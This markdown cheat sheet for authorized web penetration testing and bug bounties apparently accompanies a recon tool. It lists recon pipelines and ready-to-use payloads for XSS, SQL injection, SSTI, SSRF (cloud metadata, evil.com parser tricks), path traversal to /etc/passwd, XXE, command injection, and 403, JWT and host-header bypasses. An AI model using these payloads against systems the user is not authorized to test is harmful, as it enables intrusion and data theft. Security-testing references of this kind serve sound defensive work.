# Web pentest oneliners & payloads

A curated field reference distilled from common bug-bounty / web-pentest
methodology. **Authorized targets only.** `bounty_recon` automates most of the
confirm-first checks below; this is for the manual work around it.

> Feed authenticated surface back into the tool:
> `bounty-recon -t TARGET --all --burp burp_items.xml` (or `--urls urls.txt`).

---

## 1. Recon oneliners

```bash
# Subdomains (passive) -> live -> crawl -> params
subfinder -d target.com -all -silent | httpx -silent > live.txt
cat live.txt | katana -silent -jc -kf all -d 3 | tee urls.txt
cat urls.txt | gau --subs | anew urls.txt

# Only parameterized URLs, de-duplicated by shape
cat urls.txt | grep '=' | qsreplace -a | uro | tee params.txt

# Classify params by likely bug class (what bounty_recon's surface map does)
gf xss   < urls.txt | tee gf-xss.txt
gf ssrf  < urls.txt | tee gf-ssrf.txt
gf redirect < urls.txt | tee gf-redirect.txt
gf sqli  < urls.txt | tee gf-sqli.txt
gf lfi   < urls.txt | tee gf-lfi.txt

# JS files -> endpoints + secrets
cat live.txt | katana -silent -jc | grep '\.js' \
  | nuclei -silent -t http/exposures/ -tags js,token
```

## 2. Content discovery

```bash
ffuf -u https://target.com/FUZZ -w raft-medium-directories.txt \
  -mc 200,204,301,302,307,401,403 -ac -r
feroxbuster -u https://target.com -w seclists/Discovery/Web-Content/common.txt --auto-tune
# API routes specifically
ffuf -u https://target.com/api/FUZZ -w api-endpoints.txt -mc all -fc 404
```

## 3. Injection payloads (confirm, don't guess)

### XSS
```
"><svg onload=alert(document.domain)>
'"><img src=x onerror=alert(1)>
javascript:alert(1)                 # in url/redirect params
{{constructor.constructor('alert(1)')()}}   # client-side template / AngularJS
```
Confirm with a real browser or `dalfox url https://target/?q=FUZZ`.

### SQLi (error / boolean / time)
```
'            "            `            \
' AND '1'='1   vs   ' AND '1'='2          # boolean differential
' AND SLEEP(5)-- -        (MySQL)          # time-based (confirm w/ Welch t-test)
' AND pg_sleep(5)-- -     (PostgreSQL)
'; WAITFOR DELAY '0:0:5'-- -   (MSSQL)
sqlmap -u "https://t/p?id=1" -p id --batch --level 5 --risk 3
```

### SSTI
```
{{7*7}}  ${7*7}  <%= 7*7 %>  #{7*7}  *{7*7}   -> look for 49
{{7*'7'}}  -> 7777777 (Jinja2) vs 49 (Twig) to fingerprint the engine
```

### SSRF
```
http://169.254.169.254/latest/meta-data/          # AWS IMDSv1
http://metadata.google.internal/computeMetadata/v1/   (Metadata-Flavor: Google)
http://127.0.0.1  http://127.1  http://2130706433  http://[::1]
http://localhost#@evil.com   http://evil.com@127.0.0.1   # parser confusion
gopher://127.0.0.1:6379/_   dict://127.0.0.1:11211/   file:///etc/passwd
```

### LFI / path traversal
```
../../../../etc/passwd        ....//....//etc/passwd
..%2f..%2f..%2fetc%2fpasswd   %2e%2e%2f...        # single/double encode
php://filter/convert.base64-encode/resource=index.php
```

### XXE
```xml
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>
```

### Command injection
```
;id   |id   `id`   $(id)   &&id   ||id
;sleep 5   |sleep 5   $(sleep 5)         # blind -> time-based
```

## 4. Auth / logic bypasses

```
# 403 / 401 bypass
/admin -> /admin/  /admin/.  /admin//  /admin%2f  /admin..;/  /ADMIN
Header: X-Original-URL: /admin   X-Rewrite-URL: /admin
Header: X-Forwarded-For: 127.0.0.1   X-Custom-IP-Authorization: 127.0.0.1

# Host-header / password-reset poisoning
Host: evil.com          X-Forwarded-Host: evil.com
-> check reset-link / Location / absolute URLs for evil.com

# Mass assignment / IDOR
add "role":"admin" / "is_admin":true to the JSON body
increment/UUID-swap id, user_id, account, order_id -> other users' data

# NoSQL operator injection
user[$ne]=x&pass[$ne]=x        {"user":{"$gt":""},"pass":{"$gt":""}}

# JWT
alg:none (strip signature)   HS/RS confusion   weak HMAC secret (hashcat -m 16500)
```

## 5. Validation gate (before reporting)

1. **Reproduce** from a clean session / second account.
2. **Confirm impact**, don't just show reflection — prove the effect (the marker
   evaluated, the file read, the redirect followed, the other user's data).
3. **Severity** by real impact (CVSS 3.1), not payload scariness.
4. One clear PoC, minimal steps, redact secrets/PII.

This mirrors `bounty_recon`'s philosophy: a finding is only emitted when the
payload's effect is actually observed.
